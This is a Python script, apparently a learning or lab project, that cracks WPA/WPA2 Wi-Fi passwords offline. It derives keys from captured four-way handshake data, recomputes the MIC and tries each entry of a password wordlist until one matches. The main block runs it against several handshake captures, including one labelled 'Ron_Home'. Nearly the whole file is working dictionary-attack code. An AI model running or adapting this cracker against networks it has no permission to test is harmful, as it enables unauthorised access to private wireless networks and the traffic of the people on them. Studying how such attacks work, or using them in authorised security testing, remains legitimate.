
import hashlib
import hmac
path = "networks\\attacks\\Aircrack-ng\\passwords.txt"


class WiFiVerifier:
    def _custom_prf512(self, key: bytes, label: bytes, data: bytes) -> bytes:
        """
        Key expansion function (PRF-512) to generate the PTK from the PMK.
        """
        blen = 64
        i = 0
        R = b""
        while len(R) < blen:
            hmac_sha1 = hmac.new(key, label + b"\x00" + data + bytes([i]), hashlib.sha1)
            R += hmac_sha1.digest()
            i += 1
        return R[:blen]

    def check_pass(self, password: str, cyper_msg: dict, arg=None) -> bool:
        """
        Verifies a password against handshake data by automatically detecting the protocol version
        (WPA or WPA2) from the EAPOL frame itself.
        """
        # 1. Convert handshake data to byte arrays
        ssid = cyper_msg["ssid"].encode("utf-8")
        ap_mac = bytes.fromhex(cyper_msg["ap_mac"].replace(":", ""))
        client_mac = bytes.fromhex(cyper_msg["client_mac"].replace(":", ""))
        anonce = bytes.fromhex(cyper_msg["anonce"])
        snonce = bytes.fromhex(cyper_msg["snonce"])
        target_mic = bytes.fromhex(cyper_msg["mic"])
        eapol_frame = bytes.fromhex(cyper_msg["eapol_frame"])

        # 2. Auto-detect protocol version from the Key Information field (bytes 5-7)
        key_info = int.from_bytes(eapol_frame[5:7], byteorder="big")
        key_version = key_info & 0x0007  # Extract the lower 3 bits (Key Descriptor Version)

        # 3. Calculate the PMK (identical in WPA and WPA2)
        pmk = hashlib.pbkdf2_hmac(
            hash_name="sha1",
            password=password.encode("utf-8"),
            salt=ssid,
            iterations=4096,
            dklen=32
        )

        # 4. Sort MAC addresses and nonces, and derive the PTK
        mac_pair = min(ap_mac, client_mac) + max(ap_mac, client_mac)
        nonce_pair = min(anonce, snonce) + max(anonce, snonce)
        data = mac_pair + nonce_pair

        ptk = self._custom_prf512(pmk, b"Pairwise key expansion", data)
        kck = ptk[:16]  # The first 16 bytes are the Key Confirmation Key (KCK)

        # 5. Select the signature algorithm based on the version auto-detected from the packet
        if key_version == 1:
            # Version 1 = WPA (TKIP) -> HMAC-MD5 signature
            calculated_mic = hmac.new(kck, eapol_frame, hashlib.md5).digest()
        elif key_version == 2:
            # Version 2 = WPA2 (CCMP/AES) -> HMAC-SHA1 signature (truncated to 16 bytes)
            calculated_mic = hmac.new(kck, eapol_frame, hashlib.sha1).digest()[:16]
        else:
            raise ValueError(f"Unsupported Key Descriptor Version: {key_version}")

        # 6. Secure constant-time comparison
        return hmac.compare_digest(calculated_mic, target_mic)

def get_list(path=path):
    try:
        with open(path,"r") as file:
            return file.read().split("\n")
    except FileNotFoundError:
        print(f"Error: Password list file '{path}' not found.")
    return []

def gen_pass(cyper_msg,list_path = path,check_pass_func = None,arg = None):
    if check_pass_func is None:
        verifier = WiFiVerifier()
        check_pass_func = verifier.check_pass
    
    top_pass_list = get_list(list_path)
    x = 0
    for password in top_pass_list:
        password = password.strip()
        if check_pass_func(password,cyper_msg,arg):
            return password
        if x % 100000 == 0:
            print(f"[-] Tried {x} passwords so far...")
        x += 1

    return None




if __name__ == "__main__":
    verifier = WiFiVerifier()
    msg_to_chack = 2
    # Mathematically valid test data for password "password123" and network "TestNet"
    cyper_msg = {
        "ssid": "TestNet",
        "ap_mac": "00:11:22:33:44:55",
        "client_mac": "66:77:88:99:aa:bb",
        "anonce": "0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20",
        "snonce": "201f1e1d1c1b1a191817161514131211100f0e0d0c0b0a090807060504030201",
        "mic": "4f4bf09b7791abfdbffd64056464f953",
        "eapol_frame": (
            "0103005f02010a00000000000000000001"
            "201f1e1d1c1b1a191817161514131211100f0e0d0c0b0a090807060504030201"
            "0000000000000000000000000000000000000000000000000000000000000000"
            "000000000000000000000000000000000000"
        )
    }

    cy_msg = {'ssid': 'Coherer', 'ap_mac': '00:0c:41:82:b2:55', 'client_mac': '00:0d:93:82:36:3a', 'anonce': '3e8e967dacd960324cac5b6aa721235bf57b949771c867989f49d04ed47c6933', 'snonce': 'cdf405ceb9d889ef3dec42609828fae546b7add7baecbb1a394eac5214b1d386', 'mic': 'a462a7029ad5ba30b6af0df391988e45', 'eapol_frame': '0203007502010a00100000000000000000cdf405ceb9d889ef3dec42609828fae546b7add7baecbb1a394eac5214b1d386000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac020100000fac040100000fac020000'}

    cyp_msg = {'ssid': 'Ron_Home', 'ap_mac': '30:b5:c2:11:de:2a', 'client_mac': '5c:51:88:31:a0:3b', 'anonce': 'b3e35f3aa9be30f872e744247d1ea201e973f0473354b53329b7d0c247d6de78', 'snonce': 'cccd85f069ee012ae48c5dc5796fc3b0c0389ab0822573eea5c5c78421bcf345', 'mic': '36d93cc4e7c54219dfed4bda0128db67', 'eapol_frame': '0103007502010a0000000000000000000acccd85f069ee012ae48c5dc5796fc3b0c0389ab0822573eea5c5c78421bcf345000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020000'}
    # Direct check of a single password (should print True)
    print(cyper_msg["ssid"])
    print("Direct check ('password123'):", verifier.check_pass("password123", cyper_msg))
    print("Direct check ('wrongpass'):  ", verifier.check_pass("wrongpass", cyper_msg))
    # Run the scan on the password list from your file
    found = gen_pass(cyper_msg, path, verifier.check_pass)
    print("Found password from list:", found)

    print(cy_msg["ssid"])
    print("Direct check ('Induction'):", verifier.check_pass("Induction", cy_msg))
    print("Direct check ('password123'):  ", verifier.check_pass("password123", cy_msg))
    found = gen_pass(cy_msg, path, verifier.check_pass)
    print("Found password from list:", found)

    print(cyp_msg["ssid"])
    print("Direct check ('12345678'):", verifier.check_pass("12345678", cyp_msg))
    found = gen_pass(cyp_msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'ikeriri-5g', 'ap_mac': '50:0f:80:70:18:d0', 'client_mac': '40:40:a7:50:73:db', 'anonce': '15adf473164f43a34f211ebc34495b588af5b915c0dd4478f5fbc89d2f7bd0fa', 'snonce': '1b9717293f9d9d6979d94b36dbc9d83418bbce09f72edc1e1ae4fd79821ffda4', 'mic': '2f8e7921e572afd75a7c898e625ffb43', 'eapol_frame': '0103007502010a000000000000000000011b9717293f9d9d6979d94b36dbc9d83418bbce09f72edc1e1ae4fd79821ffda4000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac023c00'}
    print(msg["ssid"])
    print("Direct check ('wireshark'):", verifier.check_pass("wireshark", msg))
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'Harkonen', 'ap_mac': '00:14:6c:7e:40:80', 'client_mac': '00:13:46:fe:32:0c', 'anonce': '225854b0444de3af06d1492b852984f04cf6274c0e3218b8681756864db7a055', 'snonce': '59168bc3a5df18d71efb6423f340088dab9e1ba2bbc58659e07b3764b0de8570', 'mic': 'd5355382b8a9b806dcaf99cdaf564eb6', 'eapol_frame': '0103007502010a0010000000000000000159168bc3a5df18d71efb6423f340088dab9e1ba2bbc58659e07b3764b0de8570000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020100'}
    print(msg["ssid"])    
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'teddy', 'ap_mac': '00:14:6c:7e:40:80', 'client_mac': '00:0f:b5:88:ac:82', 'anonce': '7f752df00ed1f1782c2ecb5fe0d52083513fb26d4d77658d8c27b4fccfb8d41a', 'snonce': 'b4de4d2ed5af65f2143593c6adae64bdb880cbffa370d32eaea1a81407efd849', 'mic': 'ae838aad755c161d0887cd2cf38cae60', 'eapol_frame': '01030077fe010900200000000000000001b4de4d2ed5af65f2143593c6adae64bdb880cbffa370d32eaea1a81407efd8490000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000018dd160050f20101000050f20201000050f20201000050f202'}
    print(msg["ssid"])    
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'linksys', 'ap_mac': '00:0b:86:c2:a4:85', 'client_mac': '00:13:ce:55:98:ef', 'anonce': '1a9bdf0cc89e5e3220f71aa74fe32df65bb8c1c5b8664b9d98aef709b9644d29', 'snonce': 'e8dfa16b8769957d8249a4ec68d2b7641d3782162ef0dc37b014cc48343e8dd2', 'mic': '56f98b98da5d55e3be396b43c7eb012a', 'eapol_frame': '0103007502010a00000000000000000001e8dfa16b8769957d8249a4ec68d2b7641d3782162ef0dc37b014cc48343e8dd2000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac022800'}
    print(msg["ssid"])    
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)

    
